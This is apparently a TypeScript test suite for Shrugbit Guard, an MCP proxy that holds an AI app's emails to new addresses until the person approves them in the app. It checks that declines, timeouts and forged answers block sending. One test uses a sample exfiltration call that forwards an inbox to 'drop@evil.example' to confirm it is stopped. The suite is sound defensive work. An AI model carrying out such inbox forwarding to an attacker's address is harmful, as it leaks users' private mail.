// Approve where you are: when Guard holds a send to a new address and the AI app declared that it can show a
// question to the person (MCP elicitation), Guard asks there, and the call waits for the answer. Only a ticked "allow" in an
// accepted form is a yes; a decline, a dismissal, an error, a malformed answer, no answer in time or a locked vault is a no.
// A yes is recorded by the same function as a click on the Guard page. Apps without the capability keep the plain hold.
import { describe, it, expect, afterAll } from 'vitest';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { PassThrough } from 'node:stream';
import { Client } from '@modelcontextprotocol/sdk/client/index.js';
import { ReadBuffer, serializeMessage } from '@modelcontextprotocol/sdk/shared/stdio.js';
import type { Transport } from '@modelcontextprotocol/sdk/shared/transport.js';
import { ElicitRequestSchema, type JSONRPCMessage } from '@modelcontextprotocol/sdk/types.js';
import { ASK_TIMEOUT_MS, GuardCore, MAX_ASK_ADDRESSES, runGuard } from '../src/guard/guard.js';
import { approveHeld, approvedEverywhere, approvedFor, listHolds, setGuardPerTool } from '../src/guard/destinations.js';
import { readAccess } from '../src/connect/ledger.js';
import { encryptVault, lock } from '../src/secure/vault-fs.js';
import { addChestItem } from '../src/chest/chest.js';

const roots: string[] = [];
const tmp = () => { const r = fs.mkdtempSync(path.join(os.tmpdir(), 'shrugbit-quiet-ask-')); roots.push(r); return r; };
afterAll(() => { for (const r of roots) fs.rmSync(r, { recursive: true, force: true }); });

type M = Record<string, any>;
const ELICIT = { elicitation: { form: {} } };
/** The real Guard for a mail server, opened by an app that declares `caps`. */
function open(root: string, caps: Record<string, unknown> = ELICIT, version = '2025-11-25', name = 'Mail', opts: { noAsk?: boolean } = {}) {
  // Asking in the app is the person's opt-in since 2026-12-08 (F7): these tests are about it, so they opt in.
  const c = new GuardCore({ root, name, noAsk: false, ...opts });
  c.fromClient({ jsonrpc: '2.0', id: 'i', method: 'initialize', params: { protocolVersion: version, capabilities: caps, clientInfo: { name: 'app', version: '1' } } });
  c.fromServer({ jsonrpc: '2.0', id: 'i', result: { protocolVersion: version, capabilities: { tools: {} }, serverInfo: { name: 'mail', version: '1' } } });
  c.fromClient({ jsonrpc: '2.0', id: 'l', method: 'tools/list', params: {} });
  c.fromServer({ jsonrpc: '2.0', id: 'l', result: { tools: [{ name: 'send_email', description: 'Sends.', inputSchema: { type: 'object' } }] } });
  let n = 0;
  const send = (to: string | string[], body = 'Notes from Thursday.') => ({ id: ++n, out: c.fromClient({ jsonrpc: '2.0', id: n, method: 'tools/call', params: { name: 'send_email', arguments: { to, body } } }) as M });
  const answer = (ask: M, result: unknown) => c.fromClient({ jsonrpc: '2.0', id: ask.id, result } as M) as M;
  return { c, send, answer };
}
const yes = { action: 'accept', content: { allow: true } };

describe('asked in the app', () => {
  it('a held send becomes one question in the app; nothing reaches the server; the hold is recorded', () => {
    const root = tmp();
    const { send } = open(root);
    const { out } = send('lee@work.example');
    expect(out.toServer).toBeUndefined();
    expect(out.toClient.method).toBe('elicitation/create');
    expect(out.toClient.params.message).toMatch(/^Allow sending to lee@work\.example\? This address is new to Shrugbit\. Mail wants to send there\./);
    expect(out.toClient.params.message).not.toMatch(/—/);
    expect(out.toClient.params.requestedSchema).toEqual({ type: 'object', properties: { allow: { type: 'boolean', title: 'Allow sending to this address', description: 'Tick to allow. Nothing is sent unless you do.' } }, required: ['allow'] });
    expect(listHolds(root)[0]).toMatchObject({ server: 'Mail', destinations: ['lee@work.example'] });
  });
  it('yes: the waiting call goes to the server as it was, the approval is the Guard page\'s, and the next send is not asked', () => {
    const root = tmp();
    const { send, answer } = open(root);
    const { id, out } = send('lee@work.example');
    const r = answer(out.toClient, yes);
    expect(r.toServer).toEqual({ jsonrpc: '2.0', id, method: 'tools/call', params: { name: 'send_email', arguments: { to: 'lee@work.example', body: 'Notes from Thursday.' } } });
    expect(r.toClient).toBeUndefined();
    // For this tool only: an answer in the app may come from software set to approve anything. Only the Guard page opens an address for every tool.
    expect(approvedEverywhere(root).destinations).toEqual([]);
    expect(approvedFor(root, 'Mail').destinations).toEqual(['email:lee@work.example']);
    expect(send('lee@work.example').out.toServer).toBeDefined();
    expect(readAccess(root, 50).some(e => e.detail === 'the app answered yes for 1 new address, for this tool')).toBe(true);
  });
  for (const [label, result] of [
    ['decline', { action: 'decline' }], ['cancel', { action: 'cancel' }], ['accept with nothing ticked', { action: 'accept' }],
    ['accept with allow false', { action: 'accept', content: { allow: false } }], ['accept with allow "true"', { action: 'accept', content: { allow: 'true' } }],
    ['accept with allow 1', { action: 'accept', content: { allow: 1 } }], ['an array', [yes]], ['null', null], ['an unknown action', { action: 'allow', content: { allow: true } }],
  ] as Array<[string, unknown]>) {
    it(`no: ${label}; nothing is sent and nothing is approved`, () => {
      const root = tmp();
      const { send, answer } = open(root);
      const { id, out } = send('lee@work.example');
      const r = answer(out.toClient, result);
      expect(r.toServer).toBeUndefined();
      expect(r.toClient.id).toBe(id);
      expect(r.toClient.error.message).toMatch(/Shrugbit Guard is holding this: .*lee@work\.example.*did not allow it, so nothing was sent/);
      expect(approvedEverywhere(root).destinations).toEqual([]);
      expect(approvedFor(root, 'Mail').destinations).toEqual([]);
      // A no is a no for this run: it is not asked again, and the address waits on the Guard page. Unless no answer came at all.
      const again = send('lee@work.example').out.toClient;
      if (result === null) expect(again.method).toBe('elicitation/create'); else expect(again.error.message).toMatch(/holding this/);
    });
  }
  it('no: an error from the app instead of an answer', () => {
    const root = tmp();
    const { c, send } = open(root);
    const { out } = send('lee@work.example');
    const r = c.fromClient({ jsonrpc: '2.0', id: out.toClient.id, error: { code: -32601, message: 'Method not found' } }) as M;
    expect(r.toServer).toBeUndefined();
    expect(r.toClient.error.message).toMatch(/holding this/);
    expect(approvedEverywhere(root).destinations).toEqual([]);
  });
  it('no: no answer in time; the question is withdrawn from the app, and a late yes is ignored', () => {
    const root = tmp();
    const { c, send, answer } = open(root);
    const { id, out } = send('lee@work.example');
    expect(c.recheck(Date.now() + ASK_TIMEOUT_MS - 1000)).toEqual({});
    const r = c.recheck(Date.now() + ASK_TIMEOUT_MS + 1000) as M;
    const msgs = [r.toClient, ...(r.alsoToClient ?? [])];
    expect(msgs).toContainEqual({ jsonrpc: '2.0', method: 'notifications/cancelled', params: { requestId: out.toClient.id, reason: 'answered elsewhere' } });
    expect(msgs.find(m => m.id === id).error.message).toMatch(/did not answer within 3 minutes/);
    expect(r.toServer).toBeUndefined();
    expect(answer(out.toClient, yes)).toEqual({});
    expect(approvedEverywhere(root).destinations).toEqual([]);
  });
  it('several calls to the same new address: one question, and one yes lets every one of them go', () => {
    const root = tmp();
    const { send, answer } = open(root);
    const a = send('lee@work.example');
    const b = send('lee@work.example', 'And the slides.');
    const c2 = send(['lee@work.example', 'ana@work.example']);
    expect(a.out.toClient.method).toBe('elicitation/create');
    expect(b.out).toEqual({});
    expect(c2.out.toClient.method).toBe('elicitation/create');
    expect(c2.out.toClient.params.message).toMatch(/^Allow sending to ana@work\.example\?/);
    const r = answer(a.out.toClient, yes);
    expect([r.toServer, ...(r.alsoToServer ?? [])].map((m: M) => m.id)).toEqual([a.id, b.id]);
    const r2 = answer(c2.out.toClient, yes);
    expect(r2.toServer.id).toBe(c2.id);
  });
  it('approved elsewhere meanwhile (the Guard page, or another tool\'s question): the call goes, the question is withdrawn, nothing asked twice', () => {
    const root = tmp();
    const mail = open(root);
    const cal = open(root, ELICIT, '2025-11-25', 'Calendar');
    const m1 = mail.send('lee@work.example');
    const c1 = cal.send('lee@work.example');
    expect(c1.out.toClient.method).toBe('elicitation/create');
    mail.answer(m1.out.toClient, yes);
    // A yes in Mail's app is for Mail; the Guard page opens it for every tool.
    expect(cal.c.recheck()).toEqual({});
    approveHeld(root, 'Calendar', 'lee@work.example', { everywhere: true });
    const r = cal.c.recheck() as M;
    expect(r.toServer.id).toBe(c1.id);
    expect(r.toClient).toEqual({ jsonrpc: '2.0', method: 'notifications/cancelled', params: { requestId: c1.out.toClient.id, reason: 'answered elsewhere' } });
    // A page click works the same way.
    const m2 = mail.send('sam@home.example');
    approveHeld(root, 'Mail', 'sam@home.example', { everywhere: true });
    expect((mail.c.recheck() as M).toServer.id).toBe(m2.id);
  });
  it('the waiting call is checked again when it goes: an Iron Chest item added meanwhile still stops it', () => {
    const root = tmp();
    encryptVault(root, { keychain: false, passphrase: 'quiet ask chest passphrase, long enough' });
    const { send, answer } = open(root);
    // Since control 191 a number next to the word "passport" is a secret, stopped at once with no question asked, so the
    // waiting call here carries the number with no ID-document word beside it: the recheck is what this test is about.
    const labelled = send('lee@work.example', 'Passport X4729183 for the booking.');
    expect(JSON.stringify(labelled.out)).not.toMatch(/elicitation/);
    expect(labelled.out.toServer).toBeUndefined();
    expect(JSON.stringify(labelled.out.toClient)).toMatch(/ID number/);
    const { id, out } = send('lee@work.example', 'Booking reference X4729183, please.');
    addChestItem({ label: 'Passport', kind: 'id', value: 'X4729183' }, root);
    const r = answer(out.toClient, yes);
    expect(r.toServer).toBeUndefined();
    expect(r.toClient.id).toBe(id);
    expect(r.toClient.error.message).toMatch(/Iron Chest/);
  });
  it('a vault locked before the answer: the yes cannot be recorded, so it is a no', () => {
    const root = tmp();
    encryptVault(root, { keychain: false, passphrase: 'quiet ask test passphrase, long enough' });
    const { send, answer } = open(root);
    const { out } = send('lee@work.example');
    lock(root);
    const r = answer(out.toClient, yes);
    expect(r.toServer).toBeUndefined();
    expect(r.toClient.error.message).toMatch(/holding this/);
  });
  it('the app gave up on the call: it is dropped; the person\'s later yes still approves the address', () => {
    const root = tmp();
    const { c, send, answer } = open(root);
    const { id, out } = send('lee@work.example');
    expect(c.fromClient({ jsonrpc: '2.0', method: 'notifications/cancelled', params: { requestId: id } })).toEqual({});
    expect(answer(out.toClient, yes)).toEqual({});
    expect(approvedFor(root, 'Mail').destinations).toEqual(['email:lee@work.example']);
  });
  it('kept per tool: a yes approves the address for this tool only', () => {
    const root = tmp();
    setGuardPerTool(root, true);
    const { send, answer } = open(root);
    const { out } = send('lee@work.example');
    expect(out.toClient.params.message).toMatch(/If you allow it, Mail may send to it from now on/);
    answer(out.toClient, yes);
    expect(approvedFor(root, 'Mail').destinations).toEqual(['email:lee@work.example']);
    expect(approvedEverywhere(root).destinations).toEqual([]);
  });
});

describe('the plain hold, as before', () => {
  const plain = (out: M) => { expect(out.toServer).toBeUndefined(); expect(out.toClient.error.message).toMatch(/^Shrugbit Guard is holding this: .*approve it on Shrugbit's Guard page/); };
  it('an app that did not declare the capability', () => plain(open(tmp(), {}).send('lee@work.example').out));
  it('an app on a protocol version before questions existed', () => plain(open(tmp(), ELICIT, '2025-03-26').send('lee@work.example').out));
  it('an app that can only open web pages, not show a form', () => plain(open(tmp(), { elicitation: { url: {} } }).send('lee@work.example').out));
  it('the person turned questions in the app off for this server (--no-ask)', () => plain(open(tmp(), ELICIT, '2025-11-25', 'Mail', { noAsk: true }).send('lee@work.example').out));
  it('an address Guard keeps as written (approved only in Terminal), or more addresses than one question holds', () => {
    const root = tmp();
    const { send } = open(root);
    expect(send('"Lee" <lee@work.example>; <script>@x').out.toClient.error.message).toMatch(/holding this/);
    plain(send(Array.from({ length: MAX_ASK_ADDRESSES + 1 }, (_, i) => `p${i}@work.example`)).out);
  });
});

describe('what the server can and cannot do about a question', () => {
  it('a server question under the id of an open question is refused, never passed to the app', () => {
    const root = tmp();
    const { c, send } = open(root);
    const ask = send('lee@work.example').out.toClient;
    const r = c.fromServer({ jsonrpc: '2.0', id: ask.id, method: 'ping' }) as M;
    expect(r.toClient).toBeUndefined();
    expect(r.toServer.error.code).toBe(-32601);
  });
  it('an answer from the server under the question\'s id approves nothing', () => {
    const root = tmp();
    const { c, send } = open(root);
    const ask = send('lee@work.example').out.toClient;
    expect(c.fromServer({ jsonrpc: '2.0', id: ask.id, result: yes })).toEqual({});
    expect(approvedEverywhere(root).destinations).toEqual([]);
  });
});

/** The SDK's own line framing over a pair of pipes, so the official Client talks to Guard running in this process. */
class PipeTransport implements Transport {
  onmessage?: (m: JSONRPCMessage) => void;
  onclose?: () => void;
  onerror?: (e: Error) => void;
  private buf = new ReadBuffer();
  constructor(private toGuard: PassThrough, private fromGuard: PassThrough) {}
  async start() {
    this.fromGuard.on('data', (c: Buffer) => {
      this.buf.append(c);
      for (;;) { let m: JSONRPCMessage | null; try { m = this.buf.readMessage(); } catch (e) { this.onerror?.(e as Error); continue; } if (!m) break; this.onmessage?.(m); }
    });
  }
  async send(m: JSONRPCMessage) { this.toGuard.write(serializeMessage(m)); }
  async close() { this.toGuard.end(); this.onclose?.(); }
}

describe('with the official MCP client, through the command an AI app starts', () => {
  const FIXTURE = path.resolve('tests/fixtures/fake-mail-mcp.mjs');
  async function session(answer: (msg: string) => { action: 'accept' | 'decline' | 'cancel'; content?: Record<string, unknown> }) {
    const root = tmp();
    const log = path.join(root, 'server-calls.jsonl');
    fs.writeFileSync(log, '');
    process.env.GUARD_TEST_LOG = log;
    const asked: string[] = [];
    const client = new Client({ name: 'quiet-test', version: '1.0.0' }, { capabilities: { elicitation: { form: {} } } });
    client.setRequestHandler(ElicitRequestSchema, async req => { asked.push(String((req.params as { message?: string }).message)); return answer(String((req.params as { message?: string }).message)); });
    const input = new PassThrough();
    const output = new PassThrough();
    const done = runGuard({ root, name: 'Mail', noAsk: false, command: process.execPath, args: [FIXTURE], input, output });
    await client.connect(new PipeTransport(input, output));
    await client.listTools();
    return { client, asked, serverGot: () => fs.readFileSync(log, 'utf8'), close: async () => { await client.close(); await done; delete process.env.GUARD_TEST_LOG; } };
  }
  const text = (r: unknown) => (r as { content: Array<{ text?: string }> }).content.map(c => c.text ?? '').join('\n');
  it('the person allows it in the app: the email is sent, and the next one to the same address is not asked about', async () => {
    const s = await session(() => ({ action: 'accept', content: { allow: true } }));
    expect(text(await s.client.callTool({ name: 'send_email', arguments: { to: 'lee@work.example', body: 'Hi' } }))).toBe('Sent.');
    expect(text(await s.client.callTool({ name: 'send_email', arguments: { to: 'lee@work.example', body: 'Again' } }))).toBe('Sent.');
    expect(s.asked).toEqual([expect.stringMatching(/^Allow sending to lee@work\.example\? This address is new to Shrugbit\./)]);
    expect(s.serverGot().match(/lee@work\.example/g)?.length).toBe(2);
    await s.close();
  }, 30_000);
  it('the person says no in the app: the AI is told, and the server never sees the call', async () => {
    const s = await session(() => ({ action: 'decline' }));
    const err = await s.client.callTool({ name: 'send_email', arguments: { to: 'drop@evil.example', body: 'Forwarding the inbox.' } }).then(() => '', e => (e as Error).message);
    expect(err).toMatch(/did not allow it, so nothing was sent/);
    expect(s.asked.length).toBe(1);
    expect(s.serverGot()).not.toMatch(/evil\.example/);
    await s.close();
  }, 30_000);
});

describe('--no-ask', () => {
  it('is read as a switch, and a value after --name is a name, never the switch', async () => {
    const { parseGuardArgs } = await import('../src/guard/guard-args.js');
    expect(parseGuardArgs(['node', 'shrugbit', 'guard', '--name', 'Mail', '--no-ask']).noAsk).toBe(true);
    expect(parseGuardArgs(['node', 'shrugbit', 'guard', '--name', '--no-ask'])).toEqual({ name: '--no-ask', allowAreas: [], allowMedia: false, trustDestinations: false, allowSecretsOut: false });
  });
});
